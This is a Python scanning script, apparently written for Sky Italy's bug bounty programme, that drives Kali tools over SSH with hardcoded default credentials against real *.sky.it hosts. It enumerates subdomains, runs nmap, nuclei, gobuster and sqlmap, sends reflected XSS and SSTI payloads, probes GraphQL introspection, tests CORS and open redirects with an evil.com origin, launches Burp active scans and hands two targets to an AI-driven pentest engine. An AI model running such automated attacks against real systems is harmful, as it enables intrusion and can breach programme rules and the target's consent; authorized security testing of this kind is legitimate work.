#!/usr/bin/env python3
"""
Sky Italy VDP — Bug Bounty Scanner
Target: All internet facing Sky Italy assets (*.sky.it)
Bounty: P1 $500-$1000

SCOPE:
  IN:  All internet facing Sky Italy assets (GraphQL, Website)
  OUT: *skybroadband.com, *skybet.com, *skynewsarabia.com, *skynews.com.au,
       *safetytraining.sky.it, Sky UK/ROI, Sky DACH, NBCU, Comcast
       
RULES:
  - Custom header required: X-Bug-Bounty:<bugcrowdusername>
  - Provide IP in P1/P2 reports
  - No DoS/DDoS, no social engineering
  - 3rd party endpoints OOS
  - Self-XSS / Flash XSS OOS
  - CSRF on unauthenticated forms OOS
  - Open redirect without impact OOS
  - Missing headers OOS, CORS without exploitation OOS
  - Clickjacking OOS, banner grabbing OOS
"""
import asyncio
import json
import os
import sys
import time

os.environ['LOG_LEVEL'] = 'INFO'

# ── Phase 1: Subdomain Enumeration via Kali ──
def ssh_cmd(cmd: str, timeout: int = 300) -> str:
    """Run command on Kali VM."""
    import paramiko
    c = paramiko.SSHClient()
    c.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    c.connect('192.168.1.77', 22, 'kali', 'kali', timeout=10)
    _, stdout, stderr = c.exec_command(cmd, timeout=timeout)
    out = stdout.read().decode(errors='replace')
    err = stderr.read().decode(errors='replace')
    c.close()
    return out + err

def discover_sky_italy_assets():
    """Enumerate sky.it subdomains and find live targets."""
    print("\n[*] Phase 1: Sky Italy Asset Discovery")
    print("=" * 60)
    
    # Subfinder
    print("[*] Running subfinder on sky.it...")
    subs_raw = ssh_cmd(
        "subfinder -d sky.it -silent -timeout 60 2>/dev/null | sort -u | head -200",
        timeout=120
    )
    subdomains = set()
    for line in subs_raw.strip().split('\n'):
        line = line.strip()
        if line and '.' in line and not any(x in line for x in [
            'skybroadband', 'skybet', 'skynewsarabia', 'skynews.com.au',
            'safetytraining.sky.it'
        ]):
            subdomains.add(line)
    
    print(f"[+] Found {len(subdomains)} subdomains (after OOS filter)")
    
    # Also check common sky.it subdomains
    common_subs = [
        'www.sky.it', 'login.sky.it', 'api.sky.it', 'my.sky.it',
        'skygo.sky.it', 'sport.sky.it', 'cinema.sky.it', 'tg24.sky.it',
        'video.sky.it', 'store.sky.it', 'business.sky.it', 'wifi.sky.it',
        'assistenza.sky.it', 'casa.sky.it', 'famiglia.sky.it',
        'streaming.sky.it', 'now.sky.it', 'extra.sky.it', 'app.sky.it',
        'static.sky.it', 'cdn.sky.it', 'media.sky.it', 'auth.sky.it',
        'sso.sky.it', 'accounts.sky.it', 'mail.sky.it', 'webmail.sky.it',
        'admin.sky.it', 'panel.sky.it', 'cms.sky.it', 'dev.sky.it',
        'staging.sky.it', 'test.sky.it', 'beta.sky.it', 'preprod.sky.it',
        'graphql.sky.it', 'gql.sky.it', 'gateway.sky.it',
    ]
    subdomains.update(common_subs)
    
    # Check alive with httpx (with custom header)
    subs_list = '\n'.join(subdomains)
    print(f"[*] Checking {len(subdomains)} targets with httpx...")
    alive_raw = ssh_cmd(
        f"echo '{subs_list}' | httpx -silent -status-code -title -tech-detect "
        f"-H 'X-Bug-Bounty:agenticscanner' -timeout 10 -threads 20 "
        f"-mc 200,201,301,302,401,403,405 2>/dev/null | head -100",
        timeout=180
    )
    
    alive_targets = []
    for line in alive_raw.strip().split('\n'):
        line = line.strip()
        if line and ('http' in line or 'sky.it' in line):
            alive_targets.append(line)
    
    print(f"[+] {len(alive_targets)} alive targets found")
    for t in alive_targets[:20]:
        print(f"    {t}")
    
    return alive_targets, list(subdomains)

def run_burp_scan(target_url: str) -> dict:
    """Launch Burp Suite REST API scan on a target via Kali VM."""
    import json
    
    scan_config = json.dumps({
        "urls": [target_url],
        "scan_configurations": [
            {"type": "NamedConfiguration", "name": "Audit checks - all except time-based detection methods"}
        ]
    })
    
    print(f"[BURP] Launching scan: {target_url}")
    result = ssh_cmd(
        f"curl -s -X POST 'http://127.0.0.1:1337/v0.1/scan' "
        f"-H 'Content-Type: application/json' "
        f"-d '{scan_config}' 2>&1",
        timeout=30
    )
    
    # Extract task ID from Location header
    task_id = result.strip()
    print(f"[BURP] Scan started, task: {task_id}")
    return {"target": target_url, "task_id": task_id}

def check_burp_scan(task_id: str) -> dict:
    """Check Burp scan progress and results."""
    result = ssh_cmd(
        f"curl -s 'http://127.0.0.1:1337/v0.1/scan/{task_id}' 2>&1",
        timeout=30
    )
    try:
        return json.loads(result)
    except:
        return {"raw": result}

def targeted_recon(target: str, subdomains: list):
    """Run targeted recon tools on Sky Italy assets."""
    print("\n[*] Phase 2: Targeted Reconnaissance")
    print("=" * 60)
    
    findings = []
    
    # 1. Nmap on main targets
    main_targets = ['www.sky.it', 'sky.it', 'login.sky.it', 'api.sky.it', 'my.sky.it']
    for t in main_targets:
        print(f"\n[*] Nmap scan: {t}")
        nmap_out = ssh_cmd(
            f"nmap -sV -sC --top-ports 1000 -T3 --open {t} 2>/dev/null | head -60",
            timeout=120
        )
        print(nmap_out[:500])
        if 'open' in nmap_out.lower():
            findings.append({"type": "recon", "tool": "nmap", "target": t, "data": nmap_out})
    
    # 2. Nuclei on top alive targets (focused templates only)
    alive_subs = [s for s in subdomains if 'sky.it' in s][:30]
    if alive_subs:
        subs_str = ','.join(f'https://{s}' for s in alive_subs[:15])
        print(f"\n[*] Nuclei scan on {min(15, len(alive_subs))} targets...")
        nuclei_out = ssh_cmd(
            f"echo '{chr(10).join(f'https://{s}' for s in alive_subs[:15])}' | "
            f"nuclei -severity critical,high,medium -H 'X-Bug-Bounty:agenticscanner' "
            f"-timeout 10 -retries 1 -rate-limit 10 -silent 2>/dev/null | head -50",
            timeout=300
        )
        if nuclei_out.strip():
            print(f"[+] Nuclei findings:\n{nuclei_out[:1000]}")
            findings.append({"type": "nuclei", "data": nuclei_out})
    
    # 3. Security headers check on main site
    print("\n[*] Security headers: www.sky.it")
    headers_out = ssh_cmd(
        "curl -sI -H 'X-Bug-Bounty:agenticscanner' https://www.sky.it 2>/dev/null | head -30",
        timeout=30
    )
    print(headers_out[:500])
    
    # 4. GraphQL endpoint discovery (Sky Italy scope includes GraphQL tag)
    print("\n[*] GraphQL endpoint discovery...")
    graphql_paths = [
        '/graphql', '/gql', '/api/graphql', '/v1/graphql', '/query',
        '/graphql/v1', '/api/gql', '/graphql/query'
    ]
    for base in ['https://www.sky.it', 'https://api.sky.it', 'https://skygo.sky.it']:
        for gpath in graphql_paths:
            url = f"{base}{gpath}"
            gql_out = ssh_cmd(
                f"curl -s -o /dev/null -w '%{{http_code}}' "
                f"-H 'X-Bug-Bounty:agenticscanner' "
                f"-H 'Content-Type: application/json' "
                f"-d '{{\"query\":\"{{__typename}}\"}}' "
                f"'{url}' 2>/dev/null",
                timeout=15
            )
            code = gql_out.strip()
            if code and code not in ['000', '404', '403', '503', '502']:
                print(f"    [!] {url} -> {code}")
                # Introspection test
                intro_out = ssh_cmd(
                    f"curl -s -H 'X-Bug-Bounty:agenticscanner' "
                    f"-H 'Content-Type: application/json' "
                    f"-d '{{\"query\":\"{{__schema{{types{{name}}}}}}\"}}' "
                    f"'{url}' 2>/dev/null | head -100",
                    timeout=15
                )
                if '__schema' in intro_out or 'types' in intro_out:
                    print(f"    [!!] GraphQL INTROSPECTION ENABLED at {url}")
                    findings.append({
                        "type": "graphql_introspection",
                        "severity": "medium",
                        "url": url,
                        "data": intro_out[:500]
                    })
    
    # 5. Directory/file discovery on main targets
    for base in ['https://www.sky.it', 'https://login.sky.it', 'https://api.sky.it']:
        print(f"\n[*] Gobuster: {base}")
        gob_out = ssh_cmd(
            f"gobuster dir -u {base} -w /usr/share/wordlists/dirb/common.txt "
            f"-t 10 -q --no-error -H 'X-Bug-Bounty:agenticscanner' "
            f"-s '200,201,204,301,302,307,401,405' 2>/dev/null | head -30",
            timeout=120
        )
        if gob_out.strip():
            print(gob_out[:500])
            findings.append({"type": "gobuster", "target": base, "data": gob_out})
    
    return findings

def exploit_testing(alive_targets: list, recon_findings: list):
    """Phase 3: Targeted exploitation tests."""
    print("\n[*] Phase 3: Exploitation Testing (OWASP Top 10+)")
    print("=" * 60)
    
    findings = []
    tested = set()
    
    # Priority targets for web vuln testing
    priority_urls = [
        'https://www.sky.it', 'https://login.sky.it', 'https://my.sky.it',
        'https://api.sky.it', 'https://skygo.sky.it', 'https://store.sky.it',
    ]
    
    for url in priority_urls:
        if url in tested:
            continue
        tested.add(url)
        
        # XSS reflected test (manual payloads via curl — not scanner output)
        print(f"\n[*] XSS testing: {url}")
        xss_payloads = [
            '<script>alert(1)</script>',
            '"><img src=x onerror=alert(1)>',
            "'-alert(1)-'",
            '{{7*7}}',  # SSTI
        ]
        for i, payload in enumerate(xss_payloads):
            import urllib.parse
            enc_payload = urllib.parse.quote(payload)
            # Test common params
            for param in ['q', 'search', 'query', 'redirect', 'url', 'next', 'callback', 'lang']:
                test_url = f"{url}/?{param}={enc_payload}"
                xss_out = ssh_cmd(
                    f"curl -s -H 'X-Bug-Bounty:agenticscanner' "
                    f"'{test_url}' 2>/dev/null | grep -i '{payload[:15]}' | head -3",
                    timeout=15
                )
                if xss_out.strip() and payload[:10] in xss_out:
                    print(f"    [!!] XSS REFLECTED: {test_url}")
                    findings.append({
                        "type": "xss",
                        "severity": "high",
                        "url": test_url,
                        "payload": payload,
                        "evidence": xss_out[:300]
                    })
        
        # CORS test
        print(f"[*] CORS testing: {url}")
        cors_out = ssh_cmd(
            f"curl -sI -H 'X-Bug-Bounty:agenticscanner' "
            f"-H 'Origin: https://evil.com' '{url}' 2>/dev/null | grep -i 'access-control'",
            timeout=15
        )
        if 'evil.com' in cors_out.lower():
            print(f"    [!!] CORS reflects origin: {url}")
            findings.append({
                "type": "cors",
                "severity": "high",
                "url": url,
                "evidence": cors_out[:300]
            })
        
        # Open redirect test (must demonstrate impact per scope)
        for param in ['redirect', 'url', 'next', 'return', 'redir', 'goto', 'returnUrl']:
            redir_url = f"{url}/?{param}=https://evil.com"
            redir_out = ssh_cmd(
                f"curl -sI -H 'X-Bug-Bounty:agenticscanner' "
                f"'{redir_url}' 2>/dev/null | grep -i 'location'",
                timeout=15
            )
            if 'evil.com' in redir_out.lower():
                print(f"    [!!] Open Redirect: {redir_url}")
                findings.append({
                    "type": "open_redirect",
                    "severity": "medium",
                    "url": redir_url,
                    "evidence": redir_out[:300]
                })
    
    # SQLi test with sqlmap on discovered parameters
    for f in recon_findings:
        if f.get('type') == 'gobuster':
            data = f.get('data', '')
            for line in data.split('\n'):
                if '?' in line and ('200' in line or '301' in line):
                    path = line.split()[0] if line.split() else ''
                    if path and path.startswith('/'):
                        target_url = f"{f.get('target', 'https://www.sky.it')}{path}"
                        if target_url not in tested:
                            tested.add(target_url)
                            print(f"\n[*] SQLMap: {target_url}")
                            sqli_out = ssh_cmd(
                                f"sqlmap -u '{target_url}' --batch --level=3 --risk=2 "
                                f"--random-agent --tamper=space2comment "
                                f"--header='X-Bug-Bounty:agenticscanner' "
                                f"--timeout=10 --retries=2 --threads=3 2>/dev/null | tail -20",
                                timeout=180
                            )
                            if 'injectable' in sqli_out.lower():
                                print(f"    [!!] SQL INJECTION: {target_url}")
                                findings.append({
                                    "type": "sqli",
                                    "severity": "critical",
                                    "url": target_url,
                                    "evidence": sqli_out[:500]
                                })
    
    return findings

def launch_burp_scans(alive_targets: list) -> list:
    """Launch Burp Suite scans on key targets via REST API."""
    print("\n[*] Phase 4: Burp Suite Active Scanning")
    print("=" * 60)
    
    burp_tasks = []
    scan_targets = [
        'https://www.sky.it',
        'https://login.sky.it',
        'https://my.sky.it',
        'https://api.sky.it',
    ]
    
    for t in scan_targets:
        try:
            task = run_burp_scan(t)
            burp_tasks.append(task)
        except Exception as e:
            print(f"[!] Burp scan failed for {t}: {e}")
    
    return burp_tasks

def run_agentic_scan(targets: list):
    """Phase 5: Launch AgenticScanner AI for deep analysis on top targets."""
    from agenticscanner.agents.agentic_pentest import AgenticPentestEngine
    from agenticscanner.ai.provider import AIProvider
    from agenticscanner.config import AppConfig
    
    cfg = AppConfig()
    ai = AIProvider(cfg)
    
    # Pick top 3 most interesting targets
    priority = ['https://www.sky.it', 'https://login.sky.it', 'https://api.sky.it']
    
    for target in priority[:2]:
        print(f"\n[*] AgenticScanner AI deep-scan: {target}")
        engine = AgenticPentestEngine(
            target=target,
            max_iterations=40,
            output_dir='./reports/sky_italy',
            ai=ai,
            enable_rag=True,
        )
        try:
            result = asyncio.run(engine.run())
            findings = result.get('findings', [])
            print(f"[+] AI scan found {len(findings)} findings on {target}")
        except Exception as e:
            print(f"[!] AI scan error on {target}: {e}")

def main():
    print("""
╔══════════════════════════════════════════════════════════════╗
║     Sky Italy VDP — AgenticScanner Bug Bounty Edition       ║
║     Scope: All internet facing Sky Italy assets             ║
║     Custom Header: X-Bug-Bounty:agenticscanner              ║
╚══════════════════════════════════════════════════════════════╝
    """)
    
    start = time.time()
    all_findings = []
    
    # Phase 1: Asset Discovery
    alive_targets, subdomains = discover_sky_italy_assets()
    
    # Phase 2: Targeted Recon
    recon_findings = targeted_recon('https://www.sky.it', subdomains)
    all_findings.extend(recon_findings)
    
    # Phase 3: Exploitation
    vuln_findings = exploit_testing(alive_targets, recon_findings)
    all_findings.extend(vuln_findings)
    
    # Phase 4: Burp Suite
    burp_tasks = launch_burp_scans(alive_targets)
    
    # Phase 5: AI-driven deep scan
    run_agentic_scan(alive_targets)
    
    duration = time.time() - start
    
    # Summary
    print(f"\n{'='*60}")
    print(f"  SKY ITALY SCAN COMPLETE — {len(all_findings)} findings in {duration:.0f}s")
    print(f"  Burp scans running: {len(burp_tasks)}")
    print(f"{'='*60}")
    
    critical = [f for f in all_findings if f.get('severity') == 'critical']
    high = [f for f in all_findings if f.get('severity') == 'high']
    medium = [f for f in all_findings if f.get('severity') == 'medium']
    
    if critical:
        print(f"\n  CRITICAL ({len(critical)}):")
        for f in critical:
            print(f"    [!] {f['type']}: {f.get('url', 'N/A')}")
    if high:
        print(f"\n  HIGH ({len(high)}):")
        for f in high:
            print(f"    [!] {f['type']}: {f.get('url', 'N/A')}")
    if medium:
        print(f"\n  MEDIUM ({len(medium)}):")
        for f in medium:
            print(f"    [!] {f['type']}: {f.get('url', 'N/A')}")
    
    # Save findings
    os.makedirs('./reports/sky_italy', exist_ok=True)
    with open('./reports/sky_italy/findings.json', 'w') as fp:
        json.dump(all_findings, fp, indent=2, default=str)
    print(f"\n  Findings saved to: reports/sky_italy/findings.json")
    
    return all_findings

if __name__ == '__main__':
    main()
